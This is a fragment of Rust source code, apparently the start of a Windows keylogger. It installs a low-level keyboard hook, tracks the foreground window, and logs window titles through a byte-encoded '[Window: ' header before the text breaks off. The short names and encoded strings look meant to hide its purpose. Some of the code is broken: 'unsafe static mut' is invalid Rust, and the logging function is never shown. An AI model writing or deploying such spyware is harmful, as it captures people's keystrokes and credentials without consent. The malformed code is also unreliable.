use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW,
    TranslateMessage, UnhookWindowsHookEx, SetWindowsHookExW, WH_KEYBOARD_LL, HC_ACTION,
    KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL,
    VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END, VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL,
    VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0,
    VK_NUMPAD1, VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7,
    VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5, VK_OEM_6,
    VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS,
    VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN, VK_RIGHT, VK_RSHIFT,
    VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE,
    VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN,
};

unsafe static mut s0: bool = false;
unsafe static mut lw0: *mut winapi::shared::windef::HWND__ = null_mut();
unsafe static mut kh0: winapi::shared::windef::HHOOK = null_mut();

fn b2s(b: &[u8]) -> String {
    b.iter().map(|&c| c as char).collect()
}

unsafe extern "system" fn h0(nc: i32, wp: WPARAM, lp: LPARAM) -> LRESULT {
    if nc == HC_ACTION {
        let p = &*(lp as *const KBDLLHOOKSTRUCT);
        if wp == WM_KEYDOWN as usize || wp == WM_SYSKEYDOWN as usize {
            let caps = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let cw = GetForegroundWindow();
            if cw != lw0 {
                lw0 = cw;
                let mut wt = vec![0u16; 256];
                GetWindowTextW(cw, wt.as_mut_ptr(), 256);
                let t = String::from_utf16_lossy(&wt);
                let pre = b2s(&[10, 10, 91, 87, 105, 110, 100, 111, 119, 58, 32]);
                let suf = b2s(&[93, 10]);
                l0(&(pre + &t.trim_end_matches('\0') + &suf));
            }
